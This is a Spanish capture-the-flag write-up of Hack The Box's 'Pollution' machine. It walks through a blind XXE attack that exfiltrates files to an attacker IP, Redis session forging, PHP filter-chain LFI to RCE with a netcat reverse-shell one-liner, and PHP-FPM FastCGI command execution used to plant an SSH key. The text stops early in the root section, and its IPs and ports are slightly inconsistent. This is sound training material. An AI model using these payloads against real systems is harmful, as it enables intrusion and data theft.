___
Tags: #cwes #hard #xxeblind
___

# Pollution

## Información General

  Pollution es una máquina Linux desafiante con varias vulnerabilidades intrincadas y sofisticadas para explotar, como XXE y aprovechar LFI para obtener RCE, así como un prototipo de contaminación. Inicialmente, obtenemos un punto de apoyo como usuario www-data leyendo archivos críticos a través de XXE y luego aprovechando LFI para obtener RCE. Además, descubrimos que php-fpm se ejecuta como usuario victor en un puerto interno del host remoto, que puede aprovecharse para moverse lateralmente desde www-data a victor. Finalmente, logramos escalar privilegios al usuario raíz explotando la contaminación del prototipo en un servicio interno de NodeJS.

**- Dificultad:** Hard <br>
**- Sistema operativo:** Linux <br> 
**- Fecha de resolución:** 28/10/2026 <br>
**- Enlace:** [Pollution](https://app.hackthebox.com/machines/Pollution)

## Listado de Vulnerabilidades Identificadas

- **Blind XXE (Inyección de Entidades Externas XML)**
    
    - **Descripción:** El panel de administración procesaba peticiones en formato XML a través del endpoint `/api`. Esto permitió implementar un ataque de XXE ciego utilizando un archivo DTD externo para exfiltrar información confidencial del sistema operativo y archivos de configuración del servidor web mediante codificación Base64.
        
- **Exposición y Vulnerabilidad de Credenciales en Archivos `.htpasswd`**
    
    - **Descripción:** Mediante la lectura de archivos a través de XXE, se localizó el fichero de configuración de Apache para el directorio de desarrolladores, el cual apuntaba a un archivo `.htpasswd` protegido con un hash MD5 de Apache (`$apr1$`). Dicho hash fue crackeado mediante `hashcat` utilizando el diccionario `rockyou.txt` para obtener la contraseña en texto plano (`r0cket`).
        
- **Envenenamiento de Sesión en Redis (Session Poisoning)**
    
    - **Descripción:** La aplicación web utilizaba Redis como gestor centralizado para almacenar las sesiones de PHP. La falta de aislamiento adecuado y el conocimiento de la contraseña de Redis permitieron acceder directamente a la base de datos en memoria y modificar o inyectar claves de sesión (`PHPREDIS_SESSION`) para falsificar privilegios de administrador y acceder al panel restringido.
        
- **Inclusión de Archivos Locales (LFI) y Ejecución Remota de Códigos (RCE) vía Cadenas de Filtros PHP**
    
    - **Descripción:** El panel de desarrolladores contenía una vulnerabilidad de tipo LFI a través del parámetro de navegación de páginas (`?page=`). Utilizando la herramienta de generación de cadenas de filtros de PHP (`php://filter`), se logró sortear las restricciones e inyectar código arbitrario en la memoria del servidor para obtener una ejecución remota de comandos (RCE) bajo los privilegios del usuario `www-data`.
        
- **Exposición Interna y Abuso de PHP-FPM (Movimiento Lateral)**
    
    - **Descripción:** El servicio PHP-FPM configurado para el usuario `victor` escuchaba de forma interna en el puerto local `127.0.0.1:9000`. Mediante el protocolo FastCGI y el envío de variables de entorno personalizadas (`auto_prepend_file`), se ejecutó código arbitrario aprovechando los privilegios del usuario `victor`, permitiendo el movimiento lateral desde `www-data` y la escritura de una clave pública SSH en su directorio personal.
        
- **Contaminación de Prototipos (Prototype Pollution) en Node.js hacia RCE**
    
    - **Descripción:** Un servicio interno de API en Node.js Express ejecutándose con privilegios v de `root` en el puerto `3000` utilizaba funciones vulnerables de fusión de objetos (como `_.merge`). Mediante el envío de un payload JSON manipulado, se contaminó el prototipo global de JavaScript para reconfigurar opciones de Node.js (`NODE_OPTIONS` y `shell`), lo que permitió ejecutar comandos del sistema como `root` y otorgar permisos SUID al binario `/bin/bash` para escalar privilegios de forma definitiva.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.92.17**
### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.92.17
```

<p align="center">
<img src="images/Pollution 63.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.92.17
```

<p align="center">
<img src="images/Pollution nmap-1.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service | Version                        |
| --------- | ------- | ------------------------------ |
| 22        | ssh     | OpenSSH 8.4p1 Debian 5+deb11u1 |
| 80        | http    | Apache httpd 2.4.54            |
| 6379/tcp  | redis   | Redis key-value store          |

### REDIS - 6379

**¿Que es REDIS?**

**Redis** (Remote Dictionary Server) es una base de datos en memoria de código abierto y de ultra alta velocidad que almacena datos en formato clave-valor en la memoria RAM, utilizándose habitualmente como sistema de caché, gestor de sesiones, motor de mensajería y cola de tareas en aplicaciones web. Destaca por ofrecer tiempos de respuesta en microsegundos y soportar estructuras de datos complejas (como listas, conjuntos o _hashes_), aunque en el ámbito del pentesting suele ser un objetivo relevante si se expone en el puerto por defecto (`6379/TCP`) sin autenticación, ya que malas configuraciones de permisos pueden permitir la lectura de datos sensibles o la ejecución remota de comandos (RCE) mediante la escritura arbitraria de archivos en el sistema.

```
redis-cli -h 10.129.92.20
```

No podemos hacernos porque no nos podemos autentificar.

<p align="center">
<img src="images/Pollution error.png" width="600" alt="Resultado de Nmap">
</p>

### HTTP - 80

La página es para una empresa que tiene algo sobre limpieza de la contaminación:

<p align="center">
<img src="images/Pollution collect.png" width="600" alt="Resultado de Nmap">
</p>

Hay una sección de contacto en la parte inferior que incluye un dominio y un correo electrónico:

<p align="center">
<img src="images/Pollutioncollect.htb.png" width="600" alt="Resultado de Nmap">
</p>

Me registro con las siguientes credenciales **dsa**:**dsa**

<p align="center">
<img src="images/Pollution registro.png" width="600" alt="Resultado de Nmap">
</p>

Al iniciaré sesión, me lleva a /home. Esta página tiene una sección con información sobre la API:

```
Pollution API monitorea la contaminación ambiental. 

Con Pollution API, puedes monitorear la situación ambiental de una zona determinada. 

Estamos desarrollando esta API para reducir los niveles de contaminación y deforestación en nuestro planeta. 

Será de código abierto y gratuita para cualquier persona que desee utilizarla y ayudar al medio ambiente.
```

<p align="center">
<img src="images/Pollution aspi.png" width="600" alt="Resultado de Nmap">
</p>

#### Subdominio Fuzz

Con la herramienta **ffuf** se buscará subdominio

```
ffuf -u http://10.129.92.20 -H "Host: FUZZ.collect.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --mc all --ac
```

<p align="center">
<img src="images/Pollution ffuf.png" width="600" alt="Resultado de Nmap">
</p>

Luego, en el fichero **/etc/hosts** se añadirá los siguientes dominios:

<p align="center">
<img src="images/Pollution passwddd.png" width="600" alt="Resultado de Nmap">
</p>

#### developers.collect.htb

Este sitio solicita autenticación HTTP al visitar:

<p align="center">
<img src="images/Pollution velopers.png" width="600" alt="Resultado de Nmap">
</p>

No hay mucho más que pueda hacer aquí por ahora.

## Shell as www-data

### Forum.collect.htb

Es un foro:

<p align="center">
<img src="images/Pollution foro.png" width="600" alt="Resultado de Nmap">
</p>

El enlace "Lista de miembros" proporciona una lista de nombres de usuarios potenciales:

<p align="center">
<img src="images/Pollution miembre lsit.png" width="600" alt="Resultado de Nmap">
</p>

El foro tiene un montón de publicaciones:

<p align="center">
<img src="images/Pollution publi.png" width="600" alt="Resultado de Nmap">
</p>

Me registro en el foro como usuario **dsa**

<p align="center">
<img src="images/Pollution mregistro foro.png" width="600" alt="Resultado de Nmap">
</p>

Investigando el foro me encuentro el siguiente hilo que habla sobre que tiene problema con la API y el usuario victor sube un archivo .txt para la solución de este problema.

<p align="center">
<img src="images/Pollution foro victor.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, una vez descargado el archivo **proxy_history.txt** se usará este [script](https://github.com/mrts/burp-suite-http-proxy-history-converter.git). ¿Cuál es el funcionamiento de este script? Este script de Python procesa el archivo de historial exportado de Burp Suite para extraer y estructurar los datos del tráfico HTTP (como métodos, URLs y cabeceras) y **convertirlos en un formato tabular CSV**, facilitando así su lectura, análisis masivo e integración en hojas de cálculo fuera de la interfaz de la herramienta. 

```
git clone https://github.com/mrts/burp-suite-http-proxy-history-converter.git

cd burp-suite-http-proxy-history-converter/
```

Se crea y activar el entorno virtual de Python

```
python3 -m venv venv
source venv/bin/activate
```

Instalar la librería que el script necesita para funcionar

```
pip install --requirement=requirements.txt

pip install backports.csv
```

Se ejecuta el script para el archivo **proxy_history.txt**

```
python burp-suite-http-proxy-history-converter/convert-burp-suite-http-proxy-history-to-csv.py proxy_history.txt
```

<p align="center">
<img src="images/Pollution proxy.png" width="600" alt="Resultado de Nmap">
</p>

Se procede a leer el archivo **proxy_history.txt.html**

```
batcat proxy_history.txt.html
```

Se encuentra lo siguiente en el archivo:

```
POST /set/role/admin HTTP/1.1
Host: collect.htb
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:104.0) Gecko/20100101 Firefox/104.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: pt-BR,pt;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Connection: close
Cookie: PHPSESSID=r8qne20hig1k3li6prgk91t33j
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
Content-Length: 38

token=ddac62a28254561001277727cb397baf
```

Esta petición HTTP de tipo **POST** envía una instrucción al servidor de **`collect.htb`** para ejecutar la acción de asignar o cambiar el rol de un usuario a administrador mediante la ruta `/set/role/admin`, autenticándose a través de la cookie de sesión de PHP (`PHPSESSID`) e incluyendo en el cuerpo del formulario un parámetro `token` para validar el proceso.

Para llevar acabo el cambio de rol, se vuelve a la pagina principal `http://collect.htb` y se loguea con el usuario que se creo anteriormente, una vez logueado se visita la siguiente url `http://collect.htb/set/role/admin` y se captura la petición con buprsuite 

<p align="center">
<img src="images/Pollution roladmin.png" width="600" alt="Resultado de Nmap">
</p>

Esta petición se manda al repeater, y se cambia el método a **POST** y añadimos el mismo token que se encontró dentro **proxy_history.txt.html**, la petición se quedaría así:

<p align="center">
<img src="images/Pollution asi.png" width="600" alt="Resultado de Nmap">
</p>

Una vez enviado la petición accedemos al siguiente enlace `http://collect.htb/admin` se observara ahora nuestro usuario puede acceder al panel de administración

<p align="center">
<img src="images/Pollution administration.png" width="600" alt="Resultado de Nmap">
</p>

Dentro de la nueva pagina me encuentro este nuevo formulario

<p align="center">
<img src="images/Pollution formulario.png" width="600" alt="Resultado de Nmap">
</p>

Se registra un nuevo usuario y se captura con burpsuite, se obtiene lo siguiente:

<p align="center">
<img src="images/Pollution das formu.png" width="600" alt="Resultado de Nmap">
</p>

Vemos que la petición utiliza un xml, por lo que puede que sea vulnerable a XML Entity Injection...

### Explotación

#### Blind XXE

Este archivo DTD (**external.dtd**) define un flujo en dos fases para la exfiltración mediante XXE ciego: primero, utiliza un filtro de PHP (`php://filter/convert.base64-encode/resource=///etc/hostname`)  para leer de forma segura el archivo `/etc/hostname` y codificar su contenido en Base64 para evitar que caracteres especiales rompan la estructura de la URL; segundo, declara dinámicamente una entidad de parámetro (`%exfiltrate;`) que toma ese contenido codificado y lanza una petición HTTP GET saliente hacia tu servidor en el puerto 8000 (`[http://10.10.14.157:8000/?x=%file](http://10.10.14.157:8000/?x=%file);`), permitiéndote capturar el resultado directamente en tus registros de red.

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://10.10.14.157:8000/?x=%file;'>">
%eval;
%exfiltrate;
```

Esta petición HTTP de tipo POST enviada al endpoint `/api` del servidor utiliza la cabecera `Content-Type: application/x-www-form-urlencoded` para entregar de forma limpia un payload de tipo parámetro de formulario, donde **`manage_api`** contiene una inyección XXE basada en una entidad externa diseñada para forzar a la aplicación a descargar y ejecutar un archivo DTD malicioso desde tu servidor atacante, alterando la estructura XML posterior que simula una petición interna de registro de usuario (`/auth/register`)

```
POST /api HTTP/1.1
Host: collect.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 261
Origin: http://collect.htb
Connection: keep-alive
Referer: http://collect.htb/admin
Cookie: PHPSESSID=ddac62a28254561001277727cb397baf
Priority: u=0

manage_api=<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://10.10.14.157:8000/external.dtd"> %xxe;]><root><method>POST</method><uri>/auth/register</uri><user><username>sda</username><password>sda</password>sda</user></root>
```

<p align="center">
<img src="images/Pollution xeblind.png" width="600" alt="Resultado de Nmap">
</p>

Antes, se abre el puerto de escucha

```
python3 -m http.server 8000
```

Se captura el contenido del fichero `/etc/hostname` en código base64.

<p align="center">
<img src="images/Pollution codigobase64.png" width="600" alt="Resultado de Nmap">
</p>

Se realiza este comando para saber el contenido del fichero `/etc/hostname`

```
echo "cG9sbHV0aW9uCg==" | base64 -d
```

<p align="center">
<img src="images/Pollution pollution.png" width="600" alt="Resultado de Nmap">
</p>

Hasta aquí se puede comprobar que se ha explotado la vulnerabilidad **Blind XXE**

La ruta `/etc/apache2/sites-enabled/` es el directorio estándar por defecto en entornos basados en Debian y Ubuntu para habilitar los sitios web en Apache mediante enlaces simbólicos, lo que permite identificar rápidamente los ficheros de configuración activos de los virtual hosts desplegados en la máquina. Sabiendo que la aplicación cuenta con directorios adicionales como `/developers/` y el `/forum`, la estrategia de análisis se orienta a inspeccionar las rutas y configuraciones expuestas para visualizar el código fuente y entender cómo se estructuran y protegen estos servicios internos dentro de la arquitectura del servidor. Por tanto, el archivo **external.dtd** se actualizará a:

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=///etc/apache2/sites-enabled/developers.collect.htb.conf">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://10.10.14.157:8000/?x=%file;'>">
%eval;
%exfiltrate;
```

Al recibir el codigo en base64 y traducirlo a texto plano se obtiene un fragmento de configuración de Apache define las directivas de control de acceso para el directorio `/var/www/developers`, implementando un sistema de autenticación HTTP básica (`AuthType Basic`) bajo el título de dominio `"Restricted Content"`. A través de la directiva `AuthUserFile`, se señala que las credenciales permitidas residen en el fichero oculto `/var/www/developers/.htpasswd`, mientras que la regla `Require valid-user` restringe la visualización del contenido exclusivamente a los usuarios que se autentiquen de forma correcta frente a dicho archivo.

<p align="center">
<img src="images/Pollution cosicas.png" width="600" alt="Resultado de Nmap">
</p>

Se vuelve actualizar el archivo .dtd

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=///var/www/developers/.htpasswd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://10.10.14.157:8000/?x=%file;'>">
%eval;
%exfiltrate;
```

Al pasarlo a texto plano se obtiene las siguientes credenciales:

<p align="center">
<img src="images/Pollution credenciales.png" width="600" alt="Resultado de Nmap">
</p>

Se usara **hashcat** para conseguir la contraseña en texto plano. Estas credenciales se guardará en un archivo llamado hash.txt

```
hashcat hash.txt /usr/share/wordlists/rockyou.txt --user --show
```

Obtenemos la contraseña en texto plano **r0cket**

<p align="center">
<img src="images/Pollution r0cket.png" width="600" alt="Resultado de Nmap">
</p>

Por otro lado, se me ocurrió la idea de mirar dentro de la página developers por curiosidad, se vuelve actualizar el archivo

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=///var/www/developers/index.php">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://10.10.14.157:8000/?x=%file;'>">
%eval;
%exfiltrate;
```

Se obtiene el siguiente script en PHP que actúa como un controlador de vistas protegido que primero verifica si el usuario se ha autenticado correctamente mediante la sesión (`$_SESSION['auth']`). Por tanto si intentamos leer el archivo **bootstrap.php** se encuentre algunas credenciales.

```
<?php
require './bootstrap.php';


if (!isset($_SESSION['auth']) or $_SESSION['auth'] != True) {
    die(header('Location: /login.php'));
}

if (!isset($_GET['page']) or empty($_GET['page'])) {
    die(header('Location: /?page=home'));
}

$view = 1;

?>

<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <script src="assets/js/tailwind.js"></script>
    <title>Developers Collect</title>
</head>

<body>
    <div class="flex flex-col h-screen justify-between">
        <?php include("header.php"); ?>
        
        <main class="mb-auto mx-24">
            <?php include($_GET['page'] . ".php"); ?>
        </main>

        <?php include("footer.php"); ?>
    </div>

</body>

</html> 
```

Se vuelve actualizar el archivo para leer el contenido del archivo **bootstrap.php**

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=///var/www/developers/bootstrap.php">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://10.10.14.157:8000/?x=%file;'>">
%eval;
%exfiltrate;
```

Este fragmento de código PHP configura la aplicación para que gestione las sesiones de usuario utilizando **Redis** como almacenamiento centralizado en lugar del sistema de archivos local, especificando la ruta de conexión al puerto local con su respectiva contraseña de autenticación (`COLLECTR3D1SPASS`) antes de inicializar la sesión mediante `session_start()`

<p align="center">
<img src="images/Pollution codigo.png" width="600" alt="Resultado de Nmap">
</p>

Se inicia redis

```
redis-cli -h collect.htb
```

Se introduce la pass

```
auth COLLECTR3D1SPASS
```

<p align="center">
<img src="images/Pollution asdsad.png" width="600" alt="Resultado de Nmap">
</p>

Este comando sirve para visualizar la cookie de session:

```
keys *
```

<p align="center">
<img src="images/Pollution gr.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, se usara el parámetro get con el objetivo de saber que contiene cada cookie de session

```
get "PHPREDIS_SESSION:ddac62a28254561001277727cb397baf"

get "PHPREDIS_SESSION:5s8u2qnch01ut0m7hrspde130d"
```

Se puede observa que una de la cookie no tiene nada asignado por tanto la idea es reiniciarlo

<p align="center">
<img src="images/Pollution cookie.png" width="600" alt="Resultado de Nmap">
</p>

#### Session Poisoning o falsificación de sesión a través de Redis.

Como el identificador de sesión actual (`5s8u2qnch01ut0m7hrspde130d`) devolvía una cadena vacía (`""`) en Redis, significa que esa sesión no tiene datos guardados y, por tanto, al intentar entrar al panel de desarrollador, el script PHP detectará que no estás autenticado y te redirigirá al login.

Al sobreescribir esa clave en Redis con el comando:

```bash
set PHPREDIS_SESSION:5s8u2qnch01ut0m7hrspde130d "username|s:3:\"dsa\";role|s:5:\"admin\";auth|s:1:\"a\";"
```

```bash
set "PHPREDIS_SESSION:p5hvt1gdcu5b16gfkkl7699a16" "username|s:3:\"dsa\";role|s:5:\"admin\";auth|s:1:\"a\";"
```


Se está inyectando directamente los datos serializados que PHP espera encontrar en la sesión del usuario. 

Se accede `http://developers.collect.htb` nos pedirá una credenciales que será las que se obtuvieron anteriormente con hashcat **developers_group**:**r0cket**. Se obtendrá el siguiente panel

<p align="center">
<img src="images/Pollution panel.png" width="600" alt="Resultado de Nmap">
</p>

De esta forma, se introducirá esas misma cookie en **Storage** - **Cookies** - **Value** y se actualizará la página.

<p align="center">
<img src="images/Pollution cookie storage.png" width="600" alt="Resultado de Nmap">
</p>

Una vez actualizado, se navegará usando esa misma cookie, la aplicación leerá los datos directamente desde Redis, validará que cumples con los requisitos de sesión (como el parámetro `auth`) y me permitirá **acceder de forma legítima al panel restringido de desarrollo** sin necesidad de pasar por el formulario de inicio de sesión convencional.

<p align="center">
<img src="images/Pollution gasdasd.png" width="600" alt="Resultado de Nmap">
</p>

Esta misma pagina deberá pasar por burpsuite

<p align="center">
<img src="images/Pollution burpsuiteadasd.png" width="600" alt="Resultado de Nmap">
</p>

#### ReverseShell

En esta pagina hay un script llamado [php_filter_chain_generator.py](https://github.com/synacktiv/php_filter_chain_generator/blob/main/php_filter_chain_generator.py) que consiste en automatizar la generación de cadenas masivas de filtros de PHP (`php://filter`) utilizando una serie predefinida de conversiones de codificación (`iconv`, `base64`, `UTF7`) para construir dinámicamente código arbitrario letra por letra en la memoria del servidor a partir de un texto o payload de entrada. De este modo, permite sortear restricciones estrictas de archivos y lograr ejecución remota de comandos (RCE) a través de una vulnerabilidad de Inclusión de Archivos Locales (LFI) sin necesidad de escribir ficheros físicos en el disco del sistema víctima.

```
python3 php_filter_chain_generator.py --chain '<?= exec($_GET[0]); ?>'
```

<p align="center">
<img src="images/Pollution phpfilter.png" width="600" alt="Resultado de Nmap">
</p>

Copiamos el código generado.

Añadiremos este payload en la parte final para que nos ejecute una reverse shell:

```
&0=rm+/tmp/f%3bmkfifo+/tmp/f%3bcat+/tmp/f|/bin/bash+-i+2%3E%261|nc+10.10.14.157+4446+%3E/tmp/f
```

En burpsuite la petición quedaría tal que así:

<p align="center">
<img src="images/Pollution guau.png" width="600" alt="Resultado de Nmap">
</p>

Antes de lanzarlo se prepara el puerto de escucha:

```
nc -lvnp 4546
```

<p align="center">
<img src="images/Pollution id wwwdata.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como Victor

### Se establece la TTY

```
python3 -c "import pty;pty.spawn('/bin/bash')"
```

**control z**

```
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
```

Este comando sirve para establecer en pantalla completa cuando se usa nano

```
stty rows 44 columns 184
```

### Enumeración

Dentro de la carpeta **/home** se encuentra la carpeta del usuario **victor** 

<p align="center">
<img src="images/Pasted image 20261111183234.png" width="600" alt="Resultado de Nmap">
</p>

Me gustaría saber que proceso esta corriendo este usuario 

```
ps aux | grep fpm
```

El usuario `victor` está ejecutando procesos de tipo **`php-fpm: pool victor`**, los cuales corresponden a procesos hijos (_workers_) gestionados por PHP-FPM y configurados para procesar solicitudes web bajo el aislamiento y los privilegios de ese usuario específico.

<p align="center">
<img src="images/Pasted image 20261111183359.png" width="600" alt="Resultado de Nmap">
</p>

También quiero saber que puertos hay abiertos en este sistema 

```
netstat -lnpt
```

Los puertos expuestos en la máquina muestran una combinación de servicios públicos e internos: el **puerto 22** (SSH) y el **puerto 80** (HTTP) están abiertos globalmente para la administración y el acceso web general, mientras que el **puerto 6379** (Redis) se encuentra expuesto hacia el exterior de forma insegura; por otro lado, los puertos resaltados en el recuadro rojo (**3000** para Node.js, **9000** para PHP-FPM y **3306** para MariaDB/MySQL) operan de manera exclusiva en `127.0.0.1` (`localhost`), lo que significa que permanecen protegidos internamente y solo son accesibles desde la propia máquina o mediante pivotes y vectores internos como los que se han estado explotando.

<p align="center">
<img src="images/Pasted image 20261111183958.png" width="600" alt="Resultado de Nmap">
</p>

Ese archivo muestra dos configuraciones, una como victor y otra como www-data:

```
cat /etc/php/8.1/fpm/pool.d/www.conf | grep -v '^;' | grep .
```

Victor esta escuchando en el puerto 9000

<p align="center">
<img src="images/Pasted image 20261111191030.png" width="600" alt="Resultado de Nmap">
</p>

A continuación, se llevará acabo el siguiente script que automatiza la explotación de **PHP-FPM** enviando variables de entorno personalizadas a través del protocolo FastCGI (cgi-fcgi), inyectando un payload PHP codificado en Base64 mediante el wrapper **auto_prepend_file** para que se ejecute al procesar un archivo legítimo existente (/var/www/developers/index.php), logrando así la ejecución remota de comandos de forma sigilosa.

```python
#!/bin/bash

PAYLOAD="<?php echo '<!--'; system('whoami'); echo '-->';" 
FILENAMES="/var/www/developers/index.php" # Existing file path

HOST=$1
B64=$(echo "$PAYLOAD"|base64)

for FN in $FILENAMES; do
    OUTPUT=$(mktemp)
    env -i \
      PHP_VALUE="allow_url_include=1"$'\n'"allow_url_fopen=1"$'\n'"auto_prepend_file='data://text/plain\;base64,$B64'" \
      SCRIPT_FILENAME=$FN SCRIPT_NAME=$FN REQUEST_METHOD=POST \
      cgi-fcgi -bind -connect $HOST:9000 &> $OUTPUT

    cat $OUTPUT
done
```

```
bash ex.sh localhost
```

<p align="center">
<img src="images/Pollution victor.png" width="600" alt="Resultado de Nmap">
</p>

Se comprueba que funciona, se modifica el script  a:

```python
#!/bin/bash

PAYLOAD="<?php echo '<!--'; system(\"$1\"); echo '-->' . \"\n\";"
FILENAMES="/var/www/developers/index.php" # Existing file path

HOST="localhost"
B64=$(echo "$PAYLOAD"|base64)

for FN in $FILENAMES; do
    OUTPUT=$(mktemp)
    env -i \
      PHP_VALUE="allow_url_include=1"$'\n'"allow_url_fopen=1"$'\n'"auto_prepend_file='data://text/plain\;base64,$B64'" \
      SCRIPT_FILENAME=$FN SCRIPT_NAME=$FN REQUEST_METHOD=POST \
      cgi-fcgi -bind -connect $HOST:9000 &> $OUTPUT

    cat $OUTPUT
done
```

Esta pequeña variación convierte al script en una herramienta interactiva y reutilizable al sustituir el comando estático anterior por la variable de posición `"$1"`, lo que permite pasar cualquier comando arbitrario como argumento al ejecutar el script en la terminal, además de añadir un salto de línea (`"\n"`) para mejorar el formato y la legibilidad de la salida dentro del comentario HTML resultante.

```
bash ex.sh "ls -la ~"
```

<p align="center">
<img src="images/Pollution gr 1.png" width="600" alt="Resultado de Nmap">
</p>

### Escribir clave SSH

Dado el acceso a Victor, escribiré mi clave pública SSH en ~/.ssh/authorized_keys. El archivo no existe en este momento, así que no tengo que preocuparme por sobrescribir nada:

```
bash ex.sh "ls -la ~/.ssh"
```

<p align="center">
<img src="images/Pollution ls la.png" width="600" alt="Resultado de Nmap">
</p>

En mi kali observo cual es mi clave pública con el siguiente comando:

```
cat ~/.ssh/id_rsa.pub
```

<p align="center">
<img src="images/Pollution asdhjkas.png" width="600" alt="Resultado de Nmap">
</p>

Escribiré mi clave y parece funcionar:

```
bash ex.sh "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQClSiW+/A4QTERGPOWkdAChuzTPDm6643d/uqkliL/hBAe7AhtOCqmbhAJhGU/e/pD/zl3psPv5Xn+7S9rueIrzuidFRFBXdBLIAkRFwp8NyTYcaYpErIk+u26deBgjJwRywAtI+/5if5oUHzCqhtZfk4AdlpbjfkZiZYPbXMhIZqNEzC/1VIDflHYuEFlelKvXqbPxqMrlx03hV8th5cY4i3OC3vSoIFyGjazQmfis3XWPI/hTVcun1a18ED04W4NB4OZPTiOppW5znroMgrgFxNopnj37RRYzmLJKHyuw0aQtnOBeVU6yWf1edYUglvdPXyoONn0w7nKr6ssOE73guUs/9FCJqIFjVwQddAxU2y+TA7PB+sX4ERHAwYllxZgi1tXTAJ8bt/dUzbSBSm5e2LDI4b20573XuEh5M2CxBit05B8lLwVH9q6Y6xUg2kKyV7SeipMBhELanE8Y7fioS1AAdLVhTZdRWYR7g58IPzmgaDQ7i/sEM7tQriu3bRepOhATMVnGw5oH8N3O9klnetXDBzlgTke2J6fV+EhYFpUk6Ldy3edD9jVNbmWVmZUFAQzEXQXdH8jp/VU01pKDge/bNYlX0yY/8/C4oaT7PnQCU57U7d6ECPbI/S2UdY5bhNs/3jxOUp5WoRQxrBwmXYL3JB+OyHxC0UIOHSGHPQ== dani@kali' > ~/.ssh/authorized_keys"
```

<p align="center">
<img src="images/Pollution asolñd.png" width="600" alt="Resultado de Nmap">
</p>

```
bash ex.sh "ls -la ~/.ssh"
```

<p align="center">
<img src="images/Pollution authorized_keys.png" width="600" alt="Resultado de Nmap">
</p>

### SSH

Con mi clave pública en Authorized_keys, puedo conectarme a través de SSH:

```
ssh victor@10.129.228.126
```

<p align="center">
<img src="images/Pollution pllutiuon.png" width="600" alt="Resultado de Nmap">
</p>

Obtenemos la flag del usuario victor por fin!!!!!

<p align="center">
<img src="images/Pollution flag.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

### Enumeración

En el directorio home de victor hay una carpeta llamada `pollution_api` :

```
ls
```

<p align="center">
<img src="images/Pollution_api.png" width="600" alt="Resultado de Nmap">
</p>

Contiene una aplicación NodeJS:

```
cd pollution_api/
ls
```

<p align="center">
<img src="images/Pollution ls.png" width="600" alt="Resultado de Nmap">
</p>

El archivo `index.js` es el punto de entrada principal que configura una aplicación web con el framework Express para que funcione como servidor local en el puerto 3000, utilizando un middleware para procesar automáticamente los datos JSON y estableciendo una ruta raíz informativa, mientras que organiza toda la lógica de la API delegando el tráfico en cuatro módulos de rutas específicos (`/auth`, `/client`, `/admin` y `/documentation`).

```bash
const express = require('express');
const app = express();
const bodyParser = require('body-parser');

app.use(bodyParser.json());

app.get('/',(req,res)=>{
    res.json({Status: "Ok", Message: 'Read documentation from api in /documentation'});
})


app.use('/auth',require('./routes/auth'));
app.use('/client',require('./routes/client'));
app.use('/admin',require('./routes/admin'));
app.use('/documentation',require('./routes/documentation'));



app.listen(3000, '127.0.0.1');
console.log('Listen on http://localhost:3000');
```

La aplicación se está ejecutando:

```
curl localhost:3000
```

<p align="center">
<img src="images/Pollution asdas.png" width="600" alt="Resultado de Nmap">
</p>

Este comando sirve para buscar y comprobar rápidamente si hay procesos de Node.js ejecutándose en el sistema operativo. La primera parte (`ps auxww`) genera una lista detallada y completa de todos los procesos activos de cualquier usuario sin recortar información, mientras que la barra vertical (`|`) junto con `grep node` actúa como un filtro que aísla y muestra únicamente las líneas que contienen la palabra "node", lo que permite identificar con precisión su estado, la ruta completa de ejecución y el usuario exacto (por ejemplo, `root`) bajo el cual está corriendo.

```
ps auxww | grep node
```

<p align="center">
<img src="images/Pollution node root.png" width="600" alt="Resultado de Nmap">
</p>

Tras una ardua investigación de los archivos que compone la carpeta **pollution_api** se descubrió que era necesario modificar el rol directamente en la base de datos tras analizar el código fuente del middleware de administración (como el archivo `admin.js`), el cual revela que el servidor realiza una estricta doble verificación: por un lado valida el token JWT del usuario, y por el otro ejecuta una consulta obligatoria a la base de datos para confirmar que el registro guardado coincida exactamente y tenga el rol de `"admin"`.

### Acceso a las API de administración

Este comando `curl` realiza una petición HTTP de tipo POST para **registrar un nuevo usuario** en la API. Envía los datos del usuario (`username` y `password` con el valor `"dsa"`) en formato JSON al servidor para que este los almacene y cree la cuenta en la base de datos.

```
curl -H "Content-type: application/json" -d '{"username":"dsa", "password":"dsa"}' localhost:3000/auth/register
```

